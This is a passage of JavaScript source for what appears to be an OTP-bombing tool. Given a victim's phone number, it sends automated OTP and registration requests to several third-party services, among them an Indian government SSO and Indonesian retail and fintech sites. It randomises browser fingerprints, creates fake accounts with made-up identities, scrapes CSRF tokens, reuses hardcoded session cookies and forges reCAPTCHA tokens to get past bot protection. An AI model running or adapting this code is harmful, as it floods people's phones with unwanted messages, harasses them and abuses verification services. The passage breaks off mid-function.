const crypto = require('crypto');
const CryptoJS = require('crypto-js');
const nodeFetch = require('node-fetch');

// ========== HELPER FUNCTIONS ==========
const now = () => new Date();
const nowTime = () => now().getTime();
const nowISO = () => now().toISOString();
const nowDate = () => nowISO().slice(0, 10);
const nowDateTime = () => nowISO().replace('T', ' ').slice(0, 19);

const sleep = (ms) => new Promise(resolve => setTimeout(resolve, ms));

// Helper functions (Enhanced Randomizer)
const generateRandom = (len, chars = '0123456789abcdef') => {
    let result = '';
    for (let i = 0; i < len; i++) {
        result += chars[Math.floor(Math.random() * chars.length)];
    }
    return result;
};

// Random profile
const getRandomProfile = (type = 'mobile') => {
    const androidModels = [
        { model: 'SM-S928B', brand: 'Samsung', os: '14' },
        { model: 'SM-S918B', brand: 'Samsung', os: '13' },
        { model: 'Pixel 8 Pro', brand: 'Google', os: '14' },
        { model: 'Pixel 7', brand: 'Google', os: '13' },
        { model: 'Xiaomi 14 Ultra', brand: 'Xiaomi', os: '14' },
        { model: 'CPH2573', brand: 'OnePlus', os: '14' },
        { model: 'V2309A', brand: 'Vivo', os: '13' }
    ];

    const iosModels = [
        { model: 'iPhone 15 Pro', os: '17_2_1' },
        { model: 'iPhone 14 Pro Max', os: '16_5' },
        { model: 'iPhone 13', os: '17_1_1' }
    ];

    const chromeVersions = ['140.0.0.0', '141.0.0.0', '142.0.0.0', '143.0.0.0', '144.0.0.0'];
    const selectedChrome = chromeVersions[Math.floor(Math.random() * chromeVersions.length)];
    const majorVersion = selectedChrome.split('.')[0];

    if (type === 'mobile') {
        const isAndroid = Math.random() > 0.3; // 70% Android / 30% iOS
        if (isAndroid) {
            const dev = androidModels[Math.floor(Math.random() * androidModels.length)];
            return {
                userAgent: `Mozilla/5.0 (Linux; Android ${dev.os}; ${dev.model}) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${selectedChrome} Mobile Safari/537.36`,
                secChUa: `"Not/A)Brand";v="8", "Chromium";v="${majorVersion}", "Google Chrome";v="${majorVersion}"`,
                secChUaMobile: '?1',
                secChUaPlatform: '"Android"'
            };
        } else {
            const dev = iosModels[Math.floor(Math.random() * iosModels.length)];
            return {
                userAgent: `Mozilla/5.0 (${dev.model}; CPU iPhone OS ${dev.os} like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1`,
                secChUa: `"Not/A)Brand";v="8", "Safari";v="17"`,
                secChUaMobile: '?1',
                secChUaPlatform: '"iOS"'
            };
        }
    } else {
        // Desktop Profile
        return {
            userAgent: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${selectedChrome} Safari/537.36`,
            secChUa: `"Not/A)Brand";v="8", "Chromium";v="${majorVersion}", "Google Chrome";v="${majorVersion}"`,
            secChUaMobile: '?0',
            secChUaPlatform: '"Windows"'
        };
    }
};

// Random bahaasa
const getRandomAcceptLanguage = () => {
    const langs = [
        'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        'id,en-US;q=0.9,en;q=0.8',
        'en-US,en;q=0.9,id;q=0.8',
        'id-ID,id;q=0.8,en-US;q=0.6,en;q=0.4,ms;q=0.2'
    ];
    return langs[Math.floor(Math.random() * langs.length)];
};

// Random zona waktu
const getRandomTimezone = () => {
    const zones = ['Asia/Jakarta', 'Asia/Makassar', 'Asia/Pontianak', 'Asia/Jayapura'];
    return zones[Math.floor(Math.random() * zones.length)];
};

// Data untuk random nama, email, password
const firstNames = ['Adit', 'Budi', 'Cindy', 'Dewi', 'Eka', 'Fajar', 'Gita', 'Hadi', 'Indah', 'Joko', 'Kiran', 'Lina', 'Maya', 'Naldi', 'Oka', 'Prita', 'Quirino', 'Rini', 'Siti', 'Tama'];
const lastNames = ['Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami', 'Nugroho', 'Hidayat', 'Santoso', 'Maulana', 'Rahman', 'Susanto', 'Purnama', 'Rizki', 'Suharto'];

const generateRandomEmail = () => {
    const first = firstNames[Math.floor(Math.random() * firstNames.length)];
    const last = lastNames[Math.floor(Math.random() * lastNames.length)];
    const num = Math.floor(Math.random() * 9000 + 1000);
    return `${first.toLowerCase()}${last.toLowerCase()}${num}@gmail.com`;
};

// Random full nama
const generateRandomFullName = () => {
    const first = firstNames[Math.floor(Math.random() * firstNames.length)];
    const last = lastNames[Math.floor(Math.random() * lastNames.length)];
    return `${first} ${last}`;
};

// Random password
const generateRandomPassword = () => {
    const chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let pass = '';
    for (let i = 0; i < 8; i++) pass += chars[Math.floor(Math.random() * chars.length)];
    return pass + '@Pass123';
};

// Random digit (untuk KTP, NPWP, dll)
const getRandomDigits = (length) => {
    let result = '';
    for (let i = 0; i < length; i++) {
        result += Math.floor(Math.random() * 10);
    }
    return result;
};

// Random alamat (huruf kecil)
const getRandomAddress = (length = 10) => {
    const chars = 'abcdefghijklmnopqrstuvwxyz';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars[Math.floor(Math.random() * chars.length)];
    }
    return result;
};

// Random workshop name (huruf + angka)
const getRandomWorkshop = (length = 12) => {
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars[Math.floor(Math.random() * chars.length)];
    }
    return result;
};

// Random company name
const getRandomCompany = (length = 10) => {
    const chars = 'abcdefghijklmnopqrstuvwxyz';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars[Math.floor(Math.random() * chars.length)];
    }
    return result;
};

// Random location (untuk Moladin)
const getRandomLocation = () => {
    const locations = [
        'KAB. BANDUNG', 'KAB. BEKASI', 'KAB. BOGOR',
        'KOTA JAKARTA PUSAT', 'KOTA JAKARTA SELATAN', 'KOTA JAKARTA TIMUR',
        'KOTA SURABAYA', 'KOTA MEDAN', 'KOTA MAKASSAR',
        'KOTA BANDUNG', 'KOTA BEKASI', 'KOTA BOGOR',
        'KOTA SEMARANG', 'KOTA YOGYAKARTA', 'KOTA BALI'
    ];
    return locations[Math.floor(Math.random() * locations.length)];
};

// Parse cookies dari response headers
const parseCookies = (resp, currentJar = '', replace = true) => {
    const setCookieHeader = resp.headers.get('set-cookie');
    if (!setCookieHeader) return currentJar;

    // node-fetch@2: bisa return string ATAU array
    const rawCookies = Array.isArray(setCookieHeader) ? setCookieHeader : [setCookieHeader];

    // Extract semua cookie (name=value)
    const newCookies = [];
    rawCookies.forEach(cookieStr => {
        cookieStr.split(',').forEach(c => {
            const trimmed = c.split(';')[0].trim();
            if (trimmed.includes('=')) newCookies.push(trimmed);
        });
    });

    if (!newCookies.length) return currentJar;

    if (!replace) {
        // APPEND mode (updateCookies)
        return currentJar + (currentJar ? '; ' : '') + newCookies.join('; ');
    }

    // REPLACE mode (updateCookie)
    const existing = currentJar ? currentJar.split('; ').reduce((acc, c) => {
        const [name] = c.split('=');
        acc[name] = c;
        return acc;
    }, {}) : {};

    newCookies.forEach(c => {
        const [name] = c.split('=');
        existing[name] = c;
    });

    return Object.values(existing).join('; ');
};

// ========== CREATE API HANDLER (VERSION NODE.JS) ==========
const createApiHandler = (handlerFn, successCondition = null) => async () => {
    try {
        const response = await handlerFn();
        const data = await response.clone().json().catch(() => null);
        const isSuccess = successCondition ? successCondition(data, response) : response.ok;
        return {
            success: isSuccess,
            sent: isSuccess ? 1 : 0,
            fail: isSuccess ? 0 : 1,
            data,
            statusCode: response.status,
            statusText: response.statusText
        };
    } catch (err) {
        // console.log(`[❌] OTP:`, err.message);
        return { success: false, sent: 0, fail: 1, error: err.message };
    }
};

// ========== FETCH API ==========
const fetchApi = async (url, options = {}, timeout = 30000) => {
    const controller = new AbortController();
    const id = setTimeout(() => controller.abort(), timeout);
    const urlStr = typeof url === 'string' ? url : (url instanceof URL ? url.href : url.url);
    const useDirect = urlStr.includes('127.0.0.1') || urlStr.includes('localhost') || !globalThis.isProxyAlive;

    const finalOptions = {
        ...options,
        signal: controller.signal,
        // ...(useDirect ? {} : { agent: globalProxyAgent }),
    };

    try {
        const response = await nodeFetch(url, finalOptions);
        return response;
    } finally {
        clearTimeout(id);
    }
};

// ========== APIs LIST ==========

module.exports = async function executeOtp(username, cleanPhone, type) {

    const profile = getRandomProfile("mobile");

    // APIs List
    const apiLists = {

        // Mode Otp
        // ------------------------------------------------
        otp: [

            // HANDICRAFT
            {
                name: 'HANDICRAFT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = raw;
                    else raw = '62' + raw;

                    const randomStr = Array.from({ length: 13 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `${randomStr}${Date.now()}@gmail.com`;


                    return fetchApi('https://www.handicraft-palace.com/wp-admin/admin-ajax.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://www.handicraft-palace.com',
                            'referer': 'https://www.handicraft-palace.com/my-account/',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: new URLSearchParams({
                            action: 'wacr_validate_and_send_otp',
                            mobile: raw,
                            email: randomEmail
                        }).toString()
                    });
                }, (data, response) => {
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // ALPHAMIND
            {
                name: 'ALPHAMIND',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const internationalPhone = '+62' + raw;
                    const randomStr = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomName = `User${randomStr}${Math.floor(Math.random() * 900) + 10}`;
                    const phpsessid = '9o1be4rov0knu7q5r85us8okan';


                    return fetchApi('https://www.alphamindpower.net/user/actions/send-register-otp-action.php', {
                        method: 'POST',
                        headers: {
                            'Accept': '*/*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/json',
                            'Origin': 'https://www.alphamindpower.net',
                            'Referer': 'https://www.alphamindpower.net/user/register-otp.php',
                            'User-Agent': profile.userAgent,
                            'Cookie': `PHPSESSID=${phpsessid}`
                        },
                        body: JSON.stringify({
                            name: randomName,
                            phone: internationalPhone
                        })
                    });
                }, (data) => data?.success === true)
            },

            // MEMZO WA
            {
                name: 'MEMZO WA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const randomName = Array.from({ length: 6 }, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${randomName}${Math.floor(Math.random() * 9000 + 1000)}@gmail.com`;
                    const randomPassword = Array.from({ length: 12 }, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 62)]).join('');


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const loginResp = await fetchApi('https://live.memzo.ai/app/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(loginResp);

                    return fetchApi('https://live.memzo.ai/adminapp/src/controllers/login_signup_send_otp.php', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://live.memzo.ai',
                            'referer': 'https://live.memzo.ai/app/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            contact: raw,
                            country_code: '62',
                            name: `yAh ${randomName}`,
                            email: randomEmail,
                            password: randomPassword,
                            is_wp: '1',
                            otp_channel: 'whatsapp',
                            is_reset: '1',
                            token_available: '0',
                            captcha_token: ''
                        }).toString()
                    });
                }, (data, response) => data?.error === false || response?.status === 200)
            },

            // NORKAROOTS
            {
                name: 'NORKAROOTS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const regResp = await fetchApi('https://sso.norkaroots.kerala.gov.in/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(regResp);

                    const html = await regResp.text();
                    let csrfToken = '';
                    let match = html.match(/name="csrf-token"\s+content="([^"]+)"/);
                    if (match) csrfToken = match[1];
                    if (!csrfToken) {
                        match = html.match(/name="_token"\s+value="([^"]+)"/);
                        if (match) csrfToken = match[1];
                    }
                    if (!csrfToken) csrfToken = 'vmDlv7OlzezOH2tipUzTtyHpxYQ1V1hDJTv9OitO';

                    return fetchApi('https://sso.norkaroots.kerala.gov.in/send-whatsapp-otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://sso.norkaroots.kerala.gov.in',
                            'referer': 'https://sso.norkaroots.kerala.gov.in/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-csrf-token': csrfToken,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            whatsapp_number: raw,
                            whatsapp_country_code: '62',
                            whatsapp_country_iso_code: 'id'
                        }).toString()
                    });
                }, (data, response) => {
                    if (data?.message && data.message.includes('sent successfully')) return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // CASHENABLE
            {
                name: 'CASHENABLE',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else if (raw.startsWith('62')) raw = '+' + raw;
                    else raw = '+62' + raw;

                    const deviceId = require('crypto').randomUUID();

                    const traceId = '00000000000000004e90e38523b1af87';
                    const parentId = '42bb1cdf1189e3b6';

                    return fetchApi('https://api.cashenable.com/authentication/v2/coreauth', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'no-cache, no-store, must-revalidate, max-age=0',
                            'content-type': 'application/json',
                            'device_id': deviceId,
                            'device_name': 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
                            'device_type': 'desktop',
                            'expires': '0',
                            'origin': 'https://desktop.labamu.co.id',
                            'pragma': 'no-cache',
                            'referer': 'https://desktop.labamu.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'cross-site',
                            'source': 'Desktop',
                            'traceparent': `00-${traceId}-${parentId}-01`,
                            'user-agent': profile.userAgent,
                            'x-datadog-origin': 'rum',
                            'x-datadog-parent-id': '4808468771545670582',
                            'x-datadog-sampling-priority': '1',
                            'x-datadog-trace-id': '5661274892573716359'
                        },
                        body: JSON.stringify({
                            identifier: raw,
                            auth_method: 'whatsapp'
                        })
                    });
                }, (data, response) => {
                    if (data?.message === 'OK' && data?.require_otp === true) return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // CMKCLUB
            {
                name: 'CMKCLUB',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);
                    const phone = raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://member.cmkclub.com/validate-mobile-number', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfToken = null;
                    let match = html.match(/<input[^>]*name="csrfmiddlewaretoken"[^>]*value="([^"]+)"/);
                    if (match) csrfToken = match[1];
                    if (!csrfToken) {
                        match = html.match(/name="csrfmiddlewaretoken"\s+value="([^"]+)"/);
                        if (match) csrfToken = match[1];
                    }
                    if (!csrfToken) return getResp;

                    return fetchApi('https://member.cmkclub.com/validate-mobile-number', {
                        method: 'POST',
                        headers: {
                            'authority': 'member.cmkclub.com',
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://member.cmkclub.com',
                            'referer': 'https://member.cmkclub.com/validate-mobile-number',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            csrfmiddlewaretoken: csrfToken,
                            mobile_number: phone
                        }).toString()
                    });
                }, (data, response) => response?.status === 302)
            },

            // BEBECLUB
            {
                name: 'BEBECLUB',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;
                    const formattedPhone = raw;

                    const registerPhone = '62' + formattedPhone.substring(1);

                    const randomName = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const childName = Array.from({ length: 6 }, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');

                    const today = new Date();
                    const birthYear = today.getFullYear() - (Math.floor(Math.random() * 2) + 1);
                    const birthMonth = Math.floor(Math.random() * 12) + 1;
                    const birthDay = Math.floor(Math.random() * 28) + 1;
                    const birthDate = `${birthYear}-${String(birthMonth).padStart(2, '0')}-${String(birthDay).padStart(2, '0')}`;

                    const password = 'Xvision666@';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const regPageUrl = 'https://bebeclub.co.id/membership/registration';
                    const getResp = await fetchApi(regPageUrl, {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();

                    let csrfToken = null;
                    const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    if (metaMatch) csrfToken = metaMatch[1];
                    if (!csrfToken) {
                        const hiddenMatch = html.match(/<input[^>]*name="_csrf_token"[^>]*value="([^"]+)"/);
                        if (hiddenMatch) csrfToken = hiddenMatch[1];
                    }

                    const generateRecaptchaToken = () => {
                        const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_';
                        const base = '0cAFcWeA5f7OIuQ5XHs5TjLdkcXp0OP83jPT5ixmRQWr3YZJKVZf6crSBTrgRSSThoVXpFAHt6KQhGBz6zDBaKXhyK1uiGREO-NMs22efpDT2s2d-0BnjW_WtrUw3-8jDlW_r50kxNTM6ogH3JdcGEKox18ty8aekYs2f8fsxVbv9JFLuk4CFMzAePEukdXXAGQdL_afsMHtJFotxtDdERsocfbJk8GxuUtVZ59NXZFswARJ_c_cNewS4QT4bNM779kFLxufDwqjNzmcTkzeJgcBHH6VUj-ql8seyESAVMNciJkCF4QiZuQYR_s9cLGRsuF5_uD35eIsdApfad5uedv6a299dR6yLIWg-TNEL1ILt9ATIj5QticJNINKwecO8F-WlvXuZlhWAtE2qtVDtAaL7WbvCuj7pJAUmUa99zHehxZxrXgf3Ee_4wcb1-E61K7agZiWYNOcwY_Ri_tDg0b7rEAEzSIzKkgbjwJo2smeJIFJlMXN92Ng3FX4rp7G0lGeQnusqwf3nVczXKiLL1lQrHzZ12WK5-1-ysrUfX586G4npdvoFXRK4u1Gsm-QIX1k-KoxkA2MFwQ93ckGGNF9tBRiZH4xmqx9y99UGQslHySCcZkjP33IlbFQ9zwhe1fYg3QeYQY9U5FjY5jIqZIkOXwd9CV-BZd5dDVaihPZWOwUugvutmgVc99DGjsZahHOCj6z0f5kZ0elsjVIBI-egTSbADuA3EIlGWJcx9hyrJCUJfgdAR--aIkQVFoJtLtPZIrtqJ5GNsx1beHJD7U9YzNDG6zxPCsmq9SyghhuN_QOFZL8MVl0SXqcxRU9mOAk9aY2HW01fWZxckfmOoKymJIzNjIj1W_o-hKBqWOBn4oiXY3VFO9U71-8owQWRGsjseR5wzpB5PXPXA9FafoIu9CTg1Fs4IMeRlPOXNp-D3-5Y55ytypB0L-CLn2kQNdfcB6D--89F9BsAYQy52LkW7j3D4ANKMIOsN0GSYLri1nmiK2ysdcVs3AlHk6Y4UsBBU03KRNBptIo9IUEIx3Cxre4Qli2qQQoYmTgXJsA6sM8Guk18PWSJlQxzkQyNWGKVFH3DqNJ_MMZsVgWs2uwTNVcKQpqUss9QSHU4ZwbiWt-k7-gsHrNeTVDutyVfc9Ey5nwcdTGi_n05c2Ol9APCLSMu5XC5IqmYvSmSvMAjRulvjhFRCuvGB0F2BmZVfIzmR4Q02mFFbEOYNlCsx6CsS0yOU4NE33SuZn9GBwO9pbMyInfCq-dkcSbWqVnh9dNE9GuHQgGWXT28_-11d6CNX8WanPwdPDBw85sYc9ezs-Dm4ChxA8vFdQNUaotGVXjBRwMm1TsR-e-cRSgHqwVbU9oiw8i_6IUiA1IgHf8q_OFG39fE0oYP0sRTSCfwcdW3th3v3y0oSJ2yOs19l-O0EkJieIcKzmi2M8nqM-EBa0CLpYb776AEuT9g5vBYjxJMZnC-rXkR-aeS2eK03cHQ305jxIlCI7cXnFX_Bun023lM7on7TSyUomdZEvfRobIZ0bSgea0gnZgMRqS5I8QyuoIihrNFNnGqLh6L-cOt1VwTSToArFga0AuTWNnp2NX6fF5wKccmw0xLK-HfGB855gfkWA-3lnEnk8xg1iKj6Wx3Q8XPPDb-Xlv2Tym27xOhzx3EfMUATtwdo0WuQKz9_IQ87uWVu3eOB1QCHXBZXgzoj9NwQPFKpKwCJxHj3CbiuRI9l0xC3dsRTKlafmuCEX2NI7e744t0sJTWmrMEyj6XjqWTMYZF2eqWKa5atduj05Sxu2fZ2DB2PB7K6EuJ2Ne4azp99g3k8z5_Rr92L5LWceosptdfRwsN1gasCv8toZal3Zz3E4GzfmCKI3NI1Mo_rWOK8MDdLZhhyM8YrUrcVI3mrYAtAkW4KvkPeADo-XKANSVscnU05kw51AztsE55MNTEKDbdqDYygXyzpqPSPlYzli6CIaSX-nua-EDt9pMcKYS3TIRdWbp9MWpaiCJIy7YVO8V78dhlSNB-1oJBzZOtW5RLE3G4IXLJUm-rabRQxIlPtcVsUhRdmQm2-1XUgcV6iCR8aeO4A8ncf_JeCNEEeCjvJCO1CPcsVT-caZcAqMF-oopDLP1vRU8i6IfDwUF74yOwrKATstJ8q3muanuiaLY2DohJMn9uEYxqIDGzYkFsBwTsz55Y66XQwj9QHMEQqR_QWneaNev-rJPyMJblfk_ZDV4-aJ1kaj-uuiQyc4lMAZ8ICBfHHQCV1kI6z8NnbpTRPnlIm3aBNixIA1WBqY4F1WtBEh6IwOoDOrx6JJRv_cmx_x0XnOwu3U2d1dnTXso2jto9acg1uhiQADfzfW2xujrhGtGAQSmPPcaVaNyU_kT0sEe2wOmEz4XKS5nbeqg';
                        const parts = [base.slice(0, 200)];
                        for (let i = 0; i < Math.floor(Math.random() * 3) + 2; i++) {
                            const len = Math.floor(Math.random() * 31) + 50;
                            parts.push(Array.from({ length: len }, () => chars[Math.floor(Math.random() * chars.length)]).join(''));
                        }
                        parts.push(base.slice(200, 400));
                        parts.push(Array.from({ length: Math.floor(Math.random() * 21) + 30 }, () => chars[Math.floor(Math.random() * chars.length)]).join(''));
                        parts.push(base.slice(400, 600));
                        parts.push(Array.from({ length: Math.floor(Math.random() * 21) + 30 }, () => chars[Math.floor(Math.random() * chars.length)]).join(''));
                        parts.push(base.slice(600));
                        return parts.join('').slice(0, 700);
                    };

                    const recaptchaToken = generateRecaptchaToken();

                    const traceId = Array.from({ length: 32 }, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const parentId = Array.from({ length: 16 }, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const traceparent = `00-${traceId}-${parentId}-01`;
                    const tracestate = `3323925@nr=0-1-4800809-538778286-${parentId}----${Date.now()}`;

                    const registerData = new URLSearchParams({
                        captcha_response: recaptchaToken,
                        member_referral_page: 'https://bebeclub.co.id/membership/login-otp',
                        member_username: registerPhone,
                        member_firstname: randomName,
                        member_lastname: '',
                        member_email: '',
                        member_password: password,
                        member_mobilephone: registerPhone,
                        member_previous_product: '',
                        member_brand_code: '3',
                        member_channel_code: '2',
                        member_subscribe_newsletter: 'true',
                        dis_children_name: childName,
                        dis_gender_code: ['1', '2'][Math.floor(Math.random() * 2)],
                        dis_birthdate: birthDate,
                        dis_previous_product: '',
                        dis_child_code: '',
                        iskodereferalevent: '',
                        textkodereferalevent: '',
                        member_mother_status_code: ['9', '10'][Math.floor(Math.random() * 2)],
                        member_pregnant_week: String(Math.floor(Math.random() * 40) + 1),
                        recaptcha_token: recaptchaToken,
                        crmtok: ''
                    });

                    const registerResp = await fetchApi('https://bebeclub.co.id/membership/api/direct/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/javascript, */*; q=0.01',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'newrelic': `{"v":[0,1],"d":{"ty":"Browser","ac":"4800809","ap":"538778286","id":"${parentId}","tr":"${traceId}","ti":${Date.now()},"tk":"3323925"}}`,
                            'origin': 'https://bebeclub.co.id',
                            'referer': 'https://bebeclub.co.id/membership/registration?referral=https://bebeclub.co.id/membership/login-otp',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'traceparent': traceparent,
                            'tracestate': tracestate,
                            'user-agent': profile.userAgent,
                            'x-newrelic-id': 'UA4HUV5TARAEUllUAQkDVFI=',
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: registerData.toString()
                    });
                    updateCookies(registerResp);

                    const registerResult = await registerResp.json().catch(() => ({}));
                    if (registerResult?.code === '20' || registerResult?.code === '200') {
                        return new Response(JSON.stringify({ success: true, statuscode: 1 }), { status: 200 });
                    }

                    let currentCsrf = csrfToken;
                    const cookieMatch = cookieJar.match(/csrf[^=]*=([^;]+)/i);
                    if (cookieMatch) currentCsrf = cookieMatch[1];
                    if (!currentCsrf) currentCsrf = 'f9eae20b2780a44a10f7023c6a32.u2Um0cn20FWj0ltYcTljjWndDETOv0edxpOn6VXtrvE.9hBVo_2AhwSS5wo2NXIUviiKdjehkhKkoP6W2zHVmruLPUmlhb-WO5WUbw';

